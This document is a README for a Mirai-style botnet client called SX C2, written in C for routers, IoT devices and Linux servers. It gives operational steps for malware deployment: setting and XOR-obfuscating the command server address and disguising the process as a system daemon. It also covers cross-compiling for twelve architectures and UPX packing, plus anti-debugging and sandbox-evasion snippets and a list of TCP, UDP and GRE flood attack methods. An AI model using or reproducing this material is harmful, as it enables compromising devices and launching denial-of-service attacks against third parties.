# SX C2 — Bot Agent

The bot agent written in **C**. Runs on victim devices (IoT, routers, Linux servers). Compiles for 12 architectures. After execution it deletes itself from disk, daemonizes, and connects to the CNC server.

---

## File Reference

| File | Purpose |
|------|---------|
| `main.c` | Entry point — init, daemonize, reconnect loop |
| `includes.h` | **Main config** — server IP, port, strings |
| `table.c / table.h` | XOR-encoded string storage and runtime decryption |
| `attack.c / attack.h` | Attack dispatcher — parses CNC command |
| `attack_tcp.c` | TCP attack implementations |
| `attack_udp.c` | UDP attack implementations |
| `antidebug.c` | Debugger and sandbox detection |
| `killer.c` | Kill competing bots, hide process |
| `resolv.c` | Lightweight DNS resolver (no libc) |
| `rand.c` | Fast PRNG |
| `checksum.c` | IP/TCP/UDP checksum calculations |
| `util.c` | General utility functions |

---

## Configuration Before Build

### 1. Set CNC server IP — `bot/includes.h`

```c
// Set your CNC server IP and port here
#define FAKE_CNC_ADDR  "1.2.3.4"
#define FAKE_CNC_PORT  1995
```

This must match your running CNC server's IP.

### 2. XOR-encode the CNC address — `bot/table.c`

Sensitive strings are stored XOR-encoded in the binary to avoid plaintext detection.

**Step 1:** Build and run the XOR tool:
```bash
cd tools
gcc xor.c -o xor
./xor "1.2.3.4" 15
```

Output:
```c
unsigned char str[] = "\x4b\x0e\x0d\x0a\x0f\x0a\x0d\x0a\x00\x00...";
unsigned int str_len = 15;
```

**Step 2:** Replace the existing entry in `bot/table.c`:
```c
// Find the TABLE_CNC_DOMAIN entry and replace with the new XOR output
add_entry(TABLE_CNC_DOMAIN, "\x4b\x0e\x0d\x0a...", 15);
```

**Step 3:** Ensure the XOR key matches between `tools/xor.c` and `bot/table.h`:
```c
// bot/table.h
#define TABLE_KEY 0xDEADBEEF   // must match the key in xor.c
```

**Every time you change server IP:**
1. Run `./xor "<new_ip>" <length>`
2. Update `bot/table.c`
3. Rebuild the bot

### 3. Process name camouflage — `bot/main.c`

```c
// The name shown in ps / top / /proc after execution
#define PROC_NAME "/usr/sbin/httpd"
// Use a believable system process name
```

---

## Build

### Automatic — `build.sh` (from project root)

```bash
cd SX-C2
chmod +x build.sh
./build.sh
```

Binaries are placed in `./release/`:
```
release/
├── sx.x86
├── sx.x86_64
├── sx.mips
├── sx.mipsel
├── sx.arm4
├── sx.arm5
├── sx.arm6
├── sx.arm7
├── sx.ppc
├── sx.m68k
├── sx.sh4
└── sx.spc
```

### Manual — single architecture

```bash
# x86_64
gcc -std=c99 -static -O3 -fomit-frame-pointer \
    -fdata-sections -ffunction-sections -Wl,--gc-sections \
    bot/*.c -lpthread \
    -o release/sx.x86_64 \
    -DMIRAI_BOT_ARCH=\"x86_64\"

# MIPS
mipsel-linux-gnu-gcc -std=c99 -static -O3 \
    bot/*.c -lpthread \
    -o release/sx.mipsel \
    -DMIRAI_BOT_ARCH=\"mipsel\"
```

### Optional UPX compression

```bash
upx --best --lzma release/sx.*
# Reduces binary size by ~60%
```

---

## Bot Behavior After Execution

```
1. Rename argv[0] to PROC_NAME       — hides in ps/top
2. Unlink self from disk             — deletes own file
3. Fork + setsid                     — become daemon
4. Close stdin / stdout / stderr
5. Block SIGTERM, SIGINT, SIGQUIT    — survive basic kill attempts
6. killer.c — kill competing processes on port 1995
7. antidebug.c — detect ptrace / SIGTRAP debugger
8. Decrypt CNC address from table
9. TCP connect to CNC:1995
10. Wait for attack commands in loop
11. On disconnect — sleep 30s, reconnect
```

---

## Attack Methods

### TCP Methods

| Method | ID | Description |
|--------|-----|-------------|
| `synflood` | 0 | SYN flood with raw socket |
| `ackflood` | 5 | ACK flood |
| `sackflood` | 6 | SACK flood |
| `tcpsocket` | 8 | High CPS TCP socket flood |
| `tcpstream` | 9 | TCP stream flood |
| `tcpwra` | 10 | WRA game server flood |
| `stomp` | 11 | Handshake bypass flood |

### UDP Methods

| Method | ID | Description |
|--------|-----|-------------|
| `udpthread` | 1 | Multi-threaded UDP flood |
| `ppsflood` | 2 | Headerless UDP — maximum PPS |
| `vseflood` | 3 | Valve Source Engine query flood |
| `stdhex` | 7 | UDP with random hex payload |

### Other

| Method | ID | Description |
|--------|-----|-------------|
| `greip` | 4 | GRE-encapsulated IP flood |

---

## Anti-Analysis — `antidebug.c`

```c
// ptrace check — detects attached debugger
ptrace(PTRACE_TRACEME, 0, 1, 0);

// SIGTRAP check — detects breakpoints
signal(SIGTRAP, trap_handler);
raise(SIGTRAP);

// If debugger detected → exit(0) silently
```

**Adding timing check for sandbox evasion** (optional addition to `main.c`):
```c
struct timespec t0, t1;
clock_gettime(CLOCK_MONOTONIC, &t0);
sleep(1);
clock_gettime(CLOCK_MONOTONIC, &t1);
// Sandboxes accelerate time — detect large jumps
if ((t1.tv_sec - t0.tv_sec) > 3) exit(0);
```

---

## XOR Table — `table.c`

All sensitive strings are XOR-encoded at compile time and decrypted at runtime.

| Name | Content |
|------|---------|
| `TABLE_CNC_DOMAIN` | CNC server IP address |
| `TABLE_CNC_PORT` | CNC port number |
| `TABLE_PROC_NAME` | Process name to show in ps |

**Adding a new XOR-encoded string:**
```c
// 1. Add ID in table.h
#define TABLE_MY_VALUE  10

// 2. Add entry in table.c inside table_init()
add_entry(TABLE_MY_VALUE, "\xXX\xXX...", len);

// 3. Use it in code
char buf[64];
table_unlock(TABLE_MY_VALUE, buf);
// buf now contains the decrypted string
```

---

## Cross-Compiler Installation

```bash
# Ubuntu/Debian
apt-get install -y \
    gcc gcc-multilib \
    gcc-arm-linux-gnueabi \
    gcc-mipsel-linux-gnu \
    gcc-powerpc-linux-gnu \
    gcc-m68k-linux-gnu \
    gcc-sh4-linux-gnu \
    gcc-sparc64-linux-gnu \
    upx-ucl
```

Or use the **xcompile toolkit** (place in `/etc/xcompile/`). The `build.sh` will find them automatically.

---

## Troubleshooting

| Issue | Cause | Fix |
|-------|-------|-----|
| `arm-linux-gnueabi-gcc: not found` | cross-compiler missing | `apt install gcc-arm-linux-gnueabi` |
| `undefined reference to pthread_*` | missing `-lpthread` | add `-lpthread` to gcc command |
| Binary fails on target device | wrong architecture | check device arch with `uname -m` |
| Bot does not connect to CNC | wrong IP in table.c | regenerate XOR with correct IP |
| `SIGKILL` immediately on target | binary architecture mismatch | confirm arch and rebuild |

---

## Quick Test (local)

```bash
# Start a mock CNC listener
nc -lvp 1995

# Run bot on same machine
./release/sx.x86_64

# You should see a new connection in nc
```
